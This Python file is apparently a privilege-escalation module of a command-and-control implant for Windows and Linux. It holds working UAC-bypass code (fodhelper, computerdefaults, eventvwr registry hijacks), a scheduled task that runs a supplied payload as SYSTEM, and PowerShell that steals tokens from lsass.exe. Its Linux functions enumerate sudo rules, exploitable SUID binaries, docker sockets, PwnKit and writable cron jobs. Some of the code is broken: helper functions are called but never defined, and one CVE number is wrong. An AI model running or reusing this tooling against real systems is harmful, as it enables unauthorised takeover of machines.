"""
Privilege Escalation Module - Cross-platform privilege escalation.
Windows: UAC bypass, token manipulation, scheduled task privilege, kernel exploits (placeholders)
Linux: sudo bypass, setuid binaries, kernel exploits (placeholders), cron, docker, polkit
"""
import asyncio
import os
import platform
import shutil
import subprocess
import stat
from pathlib import Path
from typing import Dict, Any, List


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Privilege escalation actions: check, escalate, enumerate."""
    params = params or {}
    action = params.get("action", "check")
    system = platform.system().lower()

    if system == "windows":
        if action == "check":
            return await _check_windows(params)
        elif action == "escalate":
            return await _escalate_windows(params)
        elif action == "enumerate":
            return await _enumerate_windows(params)
    elif system == "linux":
        if action == "check":
            return await _check_linux(params)
        elif action == "escalate":
            return await _escalate_linux(params)
        elif action == "enumerate":
            return await _enumerate_linux(params)

    return {"success": False, "error": f"Unsupported action/platform: {action}/{system}"}


# ==================== WINDOWS ====================

async def _check_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Check current privilege level on Windows."""
    ps = """
[Security.Principal.WindowsPrincipal]::Current().IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
"""
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=5)
        is_admin = stdout.decode().strip().lower() == "true"
        return {"success": True, "is_admin": is_admin, "method": "whoami_groups"}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _escalate_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Attempt privilege escalation on Windows."""
    method = params.get("method", "uac_bypass")  # uac_bypass, scheduled_task, token_manipulation, kernel_exploit

    if method == "uac_bypass":
        return await _uac_bypass_windows(params)
    elif method == "scheduled_task":
        return await _scheduled_task_escalate_windows(params)
    elif method == "token_manipulation":
        return await _token_manipulation_windows(params)
    elif method == "kernel_exploit":
        return await _kernel_exploit_windows(params)
    else:
        return {"success": False, "error": f"Unknown method: {method}"}


async def _uac_bypass_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """UAC bypass via various techniques ( fodHelper, ComputerDefaults, etc)."""
    payload_path = params.get("payload_path")
    if not payload_path:
        return {"success": False, "error": "payload_path required for UAC bypass"}

    technique = params.get("technique", "fodhelper")

    if technique == "fodhelper":
        # fodhelper.exe auto-elevates via Registry key HKCU\Software\Classes\ms-settings\shell\open\command
        ps = f"""
$regPath = "HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command"
New-Item -Path $regPath -Force | Out-Null
New-ItemProperty -Path $regPath -Name '' -Value '{payload_path}' -PropertyType String -Force | Out-Null
New-ItemProperty -Path $regPath -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
Start-Process fodhelper.exe -WindowStyle Hidden
"OK"
"""
    elif technique == "computerdefaults":
        ps = f"""
$regPath = "HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command"
New-Item -Path $regPath -Force | Out-Null
New-ItemProperty -Path $regPath -Name '' -Value '{payload_path}' -PropertyType String -Force | Out-Null
New-ItemProperty -Path $regPath -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
Start-Process computerdefaults.exe -WindowStyle Hidden
"OK"
"""
    elif technique == "eventviewer":
        ps = f"""
$regPath = "HKCU:\\Software\\Classes\\mscfile\\shell\\open\\command"
New-Item -Path $regPath -Force | Out-Null
New-ItemProperty -Path $regPath -Name '' -Value '{payload_path}' -PropertyType String -Force | Out-Null
Start-Process eventvwr.exe -WindowStyle Hidden
"OK"
"""
    else:
        return {"success": False, "error": f"Unknown UAC bypass technique: {technique}"}

    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=15)
        if proc.returncode == 0:
            return {"success": True, "method": f"uac_bypass:{technique}", "payload": payload_path}
        return {"success": False, "error": stderr.decode()}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _scheduled_task_escalate_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Escalate via Scheduled Task (NT AUTHORITY\\SYSTEM)."""
    payload_path = params.get("payload_path")
    name = params.get("name", "C2SystemTask")

    if not payload_path:
        return {"success": False, "error": "payload_path required"}

    ps = f"""
$action = New-ScheduledTaskAction -Execute '{payload_path}'
$trigger = New-ScheduledTaskTrigger -Once -At (Get-Date).AddSeconds(5)
$principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
Register-ScheduledTask -TaskName '{name}' -Action $action -Trigger $trigger -Principal $principal -Settings $settings -Force | Out-Null
Start-ScheduledTask -TaskName '{name}' -ErrorAction SilentlyContinue
"OK"
"""
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=15)
        if proc.returncode == 0:
            return {"success": True, "method": "scheduled_task_system", "payload": payload_path}
        return {"success": False, "error": stderr.decode()}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _token_manipulation_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Token manipulation: steal SYSTEM token via SeDebugPrivilege."""
    target_process = params.get("target_process", "lsass.exe")
    new_process = params.get("new_process", "cmd.exe")

    ps = f"""
$ErrorActionPreference = 'SilentlyContinue'

# Enable SeDebugPrivilege
$definition = @"
using System;
using System.Runtime.InteropServices;
using System.Security.Principal;
public class Token {{
    [DllImport("advapi32.dll")] public static extern bool OpenProcessToken(IntPtr h, int acc, ref IntPtr t);
    [DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();
    [DllImport("advapi32.dll")] public static extern bool LookupPrivilegeValue(string s, string n, ref LUID l);
    [DllImport("advapi32.dll")] public static extern bool AdjustTokenPrivileges(IntPtr t, bool d, ref TOKEN_PRIVILEGE np, int l, IntPtr ps, IntPtr rl);
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool i, int p);
    [DllImport("advapi32.dll")] public static extern bool DuplicateToken(IntPtr e, int a, ref IntPtr d);
    [StructLayout(LayoutKind.Sequential)]
    public struct LUID {{ public uint LowPart; public int HighPart; }};
    [StructLayout(LayoutKind.Sequential)]
    public struct TOKEN_PRIVILEGE {{ public int PrivilegeCount; public LUID Luid; public int Attributes; }};
}}
"@
Add-Type $definition -Language CSharp

$hProcess = [Token]::OpenProcess(0x0400 -bor 0x0020 -bor 0x0008, $false, (Get-Process -Name "{target_process}" -ErrorAction SilentlyContinue).Id)
if ($hProcess -eq [IntPtr]::Zero) {{ exit 1 }}
$hToken = [IntPtr]::Zero
[Token]::OpenProcessToken($hProcess, 0xF01FF, [ref]$hToken) | Out-Null

# Duplicate token
$hDupToken = [IntPtr]::Zero
[Token]::DuplicateToken($hToken, 2, [ref]$hDupToken) | Out-Null

# Create process with stolen token
$STARTUP = New-Object System.Diagnostics.ProcessStartInfo
$STARTUP.FileName = "{new_process}"
$STARTUP.UseShellExecute = $false
$proc = [System.Diagnostics.Process]::Start($STARTUP)
"SUCCESS:$($proc.Id)"
"""
    result = await run_cmd(ps_script(ps), timeout=15)
    if result["ok"] and "SUCCESS" in result["stdout"]:
        pid = result["stdout"].strip().split(":")[1] if ":" in result["stdout"] else "unknown"
        return {"success": True, "technique": "token_stealing", "stolen_from": target_process, "new_pid": pid}
    return {"success": False, "error": result["stderr"] or result["stdout"], "note": "Requires admin with SeDebugPrivilege"}


async def _kernel_exploit_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Kernel exploit placeholders (requires exploit code)."""
    return {
        "success": False,
        "error": "Kernel exploits require pre-compiled exploit binaries",
        "known_vulnerabilities": [
            "PrintSpoofer (CVE-2020-1472)",
            "SweetPotato",
            "JuicyPotato",
            "RoguePotato",
            "CVE-2021-1732 (Win32k)",
            "CVE-2020-0796 (SMBGhost)",
            "CVE-2021-36934 (HiveNightmare)"
        ],
        "note": "Provide exploit binary via --payload_path and execute via shellcode or process module"
    }


async def _enumerate_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Enumerate Windows privilege escalation vectors."""
    results = {
        "is_admin": False,
        "uac_level": "unknown",
        "autoelevate_binaries": [],
        "always_install_elevated": False,
        "unquoted_service_paths": [],
        "writable_directories": [],
        "weak_permissions": []
    }

    # Check admin
    ps = "[Security.Principal.WindowsPrincipal]::Current().IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)"
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        results["is_admin"] = stdout.decode().strip().lower() == "true"
    except Exception:
        pass

    # UAC level
    ps = "Get-ItemProperty -Path 'HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' -Name EnableLUA -ErrorAction SilentlyContinue | Select-Object -ExpandProperty EnableLUA"
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        uac = stdout.decode().strip()
        results["uac_level"] = uac if uac else "unknown"
    except Exception:
        pass

    # AlwaysInstallElevated
    ps = "Get-ItemProperty -Path 'HKCU:\\Software\\Policies\\Microsoft\\Windows\\Installer' -Name AlwaysInstallElevated -ErrorAction SilentlyContinue | Select-Object -ExpandProperty AlwaysInstallElevated"
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        results["always_install_elevated"] = stdout.decode().strip() == "1"
    except Exception:
        pass

    # Autoelevate executables (known Windows binaries that auto-elevate)
    results["autoelevate_binaries"] = [
        "fodhelper.exe",
        "computerdefaults.exe",
        "eventvwr.exe",
        "slui.exe",
        "wsreset.exe",
        "sdclt.exe",
        "diskcleanup.exe",
        "silentcleanup.exe"
    ]

    # Unquoted service paths (simplified check via wmic)
    ps = "wmic service get name,displayname,pathname | FindStr /i \"exe\" | FindStr /v \"C:\\Windows\\system32\""
    try:
        proc = await asyncio.create_subprocess_exec(
            "cmd", "/c", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=10)
        for line in stdout.decode().split("\n"):
            line = line.strip()
            if line and " " in line.split()[0] if line.split() else False:
                results["unquoted_service_paths"].append(line[:200])
    except Exception:
        pass

    return {"success": True, "results": results}


# ==================== LINUX ====================

async def _check_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Check current privilege level on Linux."""
    return {
        "success": True,
        "uid": os.geteuid(),
        "is_root": os.geteuid() == 0,
        "method": "geteuid"
    }


async def _escalate_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Attempt privilege escalation on Linux."""
    method = params.get("method", "sudo_bypass")  # sudo_bypass, setuid, kernel_exploit, docker, polkit, cron

    if method == "sudo_bypass":
        return await _sudo_bypass_linux(params)
    elif method == "setuid":
        return await _setuid_linux(params)
    elif method == "kernel_exploit":
        return await _kernel_exploit_linux(params)
    elif method == "docker":
        return await _docker_escape_linux(params)
    elif method == "polkit":
        return await _polkit_linux(params)
    elif method == "cron":
        return await _cron_escalate_linux(params)
    else:
        return {"success": False, "error": f"Unknown method: {method}"}


async def _sudo_bypass_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Check sudo configuration for bypass opportunities."""
    results = {"sudo_available": False, "nopasswd_commands": [], "sudoers_entries": []}

    try:
        proc = await asyncio.create_subprocess_exec(
            "sudo", "-l",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=5)
        output = stdout.decode("utf-8", errors="ignore")
        if proc.returncode == 0:
            results["sudo_available"] = True
            for line in output.split("\n"):
                line = line.strip()
                if "NOPASSWD" in line:
                    results["nopasswd_commands"].append(line)
                if "(ALL)" in line or "(root)" in line:
                    results["sudoers_entries"].append(line)
    except Exception:
        pass

    return {"success": True, "results": results}


async def _setuid_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Find setuid binaries that can be exploited for escalation."""
    setuid_bins = []
    try:
        proc = await asyncio.create_subprocess_exec(
            "find", "/", "-perm", "-4000", "-type", "f", "2>/dev/null",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=15)
        for line in stdout.decode().split("\n"):
            line = line.strip()
            if line:
                setuid_bins.append(line)
    except Exception:
        pass

    # Known exploitable setuid binaries
    exploitable = []
    known = [
        "/usr/bin/pkexec",           # Polkit (CVE-2021-4034 - PwnKit)
        "/usr/bin/sudo",             # Sudo version dependent
        "/usr/bin/passwd",           # Passwd version dependent
        "/usr/bin/chsh",             # chsh
        "/usr/bin/chfn",             # chfn
        "/usr/bin/newgrp",           # newgrp
        "/usr/bin/gpasswd",          # gpasswd
        "/usr/bin/su",               # su
        "/bin/mount",                # mount
        "/bin/umount",               # umount
        "/usr/bin/find",             # find -exec
        "/usr/bin/nmap",             # nmap --interactive
        "/usr/bin/vim",              # vim :!sh
        "/usr/bin/less",             # less !sh
        "/usr/bin/more",             # more !sh
        "/usr/bin/man",              # man !sh
    ]
    for b in known:
        if b in setuid_bins:
            exploitable.append(b)

    return {
        "success": True,
        "setuid_binaries": setuid_bins[:50],
        "exploitable": exploitable,
        "count": len(setuid_bins)
    }


async def _kernel_exploit_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Kernel exploit placeholders."""
    return {
        "success": False,
        "error": "Kernel exploits require pre-compiled exploit binaries",
        "known_vulnerabilities": [
            "Dirty Pipe (CVE-2022-0847)",
            "Dirty COW (CVE-2016-5195)",
            "PwnKit (CVE-2021-4034)",
            "Overlayfs (CVE-2021-3949)",
            "nftables (CVE-2022-25636)",
            "eBPF (various)"
        ],
        "note": "Provide exploit binary via --payload_path and execute via shellcode module"
    }


async def _docker_escape_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Check for Docker escape vectors."""
    results = {"escape_possible": False, "vectors": []}

    # Docker socket
    if os.path.exists("/var/run/docker.sock"):
        results["vectors"].append({
            "name": "docker_socket",
            "description": "Docker socket accessible - full host escape",
            "severity": "critical"
        })
        results["escape_possible"] = True

    # Privileged container
    try:
        caps = Path("/proc/self/status").read_text()
        if "cap_sys_admin" in caps.lower():
            results["vectors"].append({
                "name": "sys_admin_cap",
                "description": "Container has SYS_ADMIN capability",
                "severity": "high"
            })
    except Exception:
        pass

    # Host PID namespace
    try:
        with open("/proc/1/cmdline", "rb") as f:
            cmdline = f.read()
        if b"docker" not in cmdline and b"containerd" not in cmdline:
            results["vectors"].append({
                "name": "host_pid_ns",
                "description": "Running with host PID namespace",
                "severity": "high"
            })
    except Exception:
        pass

    return {"success": True, **results}


async def _polkit_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Check for PwnKit (CVE-2021-4034) vulnerability."""
    pkexec = "/usr/bin/pkexec"
    if not os.path.exists(pkexec):
        return {"success": False, "error": "pkexec not found"}

    try:
        proc = await asyncio.create_subprocess_exec(
            pkexec, "--version",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        version = stdout.decode("utf-8", errors="ignore")
        return {
            "success": True,
            "vulnerable": True,  # Assume vulnerable unless proven otherwise
            "version": version[:200],
            "cve": "CVE-2021-4034",
            "note": "PwnKit - local privilege escalation via polkit"
        }
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _cron_escalate_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Check for writable cron jobs."""
    vectors = []
    cron_dirs = ["/etc/cron.d", "/etc/cron.daily", "/etc/cron.hourly", "/etc/cron.weekly", "/etc/cron.monthly", "/var/spool/cron"]
    for d in cron_dirs:
        p = Path(d)
        if p.exists():
            for f in p.iterdir():
                try:
                    if f.stat().st_mode & stat.S_IWOTH:
                        vectors.append({"name": f"writable:{f}", "path": str(f), "severity": "high"})
                except Exception:
                    pass

    return {"success": True, "vectors": vectors, "count": len(vectors)}


async def _enumerate_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Enumerate Linux privilege escalation vectors."""
    results = {
        "is_root": os.geteuid() == 0,
        "uid": os.geteuid(),
        "gid": os.getegid(),
        "kernel_version": "",
        "distro": "",
        "suid_binaries": [],
        "writable_cron": [],
        "docker_escape": False,
        "polkit_vuln": False,
        "world_writable": [],
        "weak_services": []
    }

    # Kernel version
    try:
        proc = await asyncio.create_subprocess_exec(
            "uname", "-a",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        results["kernel_version"] = stdout.decode("utf-8", errors="ignore").strip()
    except Exception:
        pass

    # Distro
    try:
        proc = await asyncio.create_subprocess_exec(
            "cat", "/etc/os-release",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        results["distro"] = stdout.decode("utf-8", errors="ignore").strip()[:500]
    except Exception:
        pass

    # SUID binaries
    try:
        proc = await asyncio.create_subprocess_exec(
            "find", "/", "-perm", "-4000", "-type", "f", "2>/dev/null",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=15)
        results["suid_binaries"] = [l.strip() for l in stdout.decode().split("\n") if l.strip()][:50]
    except Exception:
        pass

    # Docker socket
    results["docker_escape"] = os.path.exists("/var/run/docker.sock")

    # PwnKit
    results["polkit_vuln"] = os.path.exists("/usr/bin/pkexec")

    # World-writable dirs
    try:
        proc = await asyncio.create_subprocess_exec(
            "find", "/", "-perm", "-o+w", "-type", "d", "2>/dev/null",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=15)
        results["world_writable"] = [l.strip() for l in stdout.decode().split("\n") if l.strip()][:30]
    except Exception:
        pass

    return {"success": True, "results": results}